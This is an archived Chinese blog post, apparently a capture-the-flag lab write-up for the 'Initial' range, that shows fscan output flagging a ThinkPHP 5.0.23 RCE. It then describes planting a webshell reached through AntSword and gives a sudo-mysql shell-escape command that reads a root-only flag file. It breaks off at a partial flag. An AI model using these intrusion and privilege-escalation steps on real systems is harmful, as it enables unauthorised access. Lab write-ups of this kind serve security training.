---
title: Ikalovic@Hexo
author: 伊卡洛维奇
blog_name: Ikalovic@Hexo
blog_url: https://lunereal.1kal0vic.top/
source_url: https://lunereal.1kal0vic.top/2025/11/27/%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83
published_at: '2025-11-27'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- 签到
summary: Initial使用fscan扫描， 123456789101112131415 ___ _ / _ \ ___ ___ _ __ __ _ ___| | __ / /_\/____/ __|/ __| '__/ _` |/ __|
  |/ // /_\\_____\__ \ (__| | | (_| | (__|
license: 版权归原作者所有
content_hash: sha256:e12e9b8f55a259dff708127fd916f84357160bf0e23ad7850368648666233c02
---

> **原文标题**：Ikalovic@Hexo
> **作者 / 博客**：伊卡洛维奇（[Ikalovic@Hexo](https://lunereal.1kal0vic.top/)）
> **原文链接**：<https://lunereal.1kal0vic.top/2025/11/27/%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83>
> **发布日期**：2025-11-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Initial

使用fscan扫描，

```
   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
39.99.142.78:80 open
39.99.142.78:22 open
[*] alive ports len is: 2
start vulscan
[*] WebTitle http://39.99.142.78       code:200 len:5578   title:Bootstrap Material Admin
[+] PocScan http://39.99.142.78 poc-yaml-thinkphp5023-method-rce poc1
已完成 2/2
[*] 扫描结束,耗时: 28.3778137s
```

发现存在 80端口的http和22端口的ssh服务，并且存在thinkphp rce漏洞。

使用软件执行命令。

![f78cb10776e241c7508eabadbac481f3](https://lunereal.1kal0vic.top/2025/11/27/%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83/Users\30882\Desktop\个人博客\source\images\img\春秋云境\f78cb10776e241c7508eabadbac481f3.png)

发现无回显，于是写入后门再用蚁剑访问。用蚁剑打开虚拟终端，接下来就是要提权。

使用命令“sudo -l”可以发现我们自己是www-data权限。

```
(www-data:/var/www/html) $ sudo -l
Matching Defaults entries for www-data on ubuntu-web01:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
User www-data may run the following commands on ubuntu-web01:
    (root) NOPASSWD: /usr/bin/mysql
```

**(root) NOPASSWD: /usr/bin/mysql**

这说明我们可以通过通过 `sudo` 高权限运行 `mysql`，进而能够执行 `root`权 限才能执行的命令。

通过命令”sudo mysql -e ‘! cat /root/flag/flag01.txt’”

获得flag01:flag{60b53231-
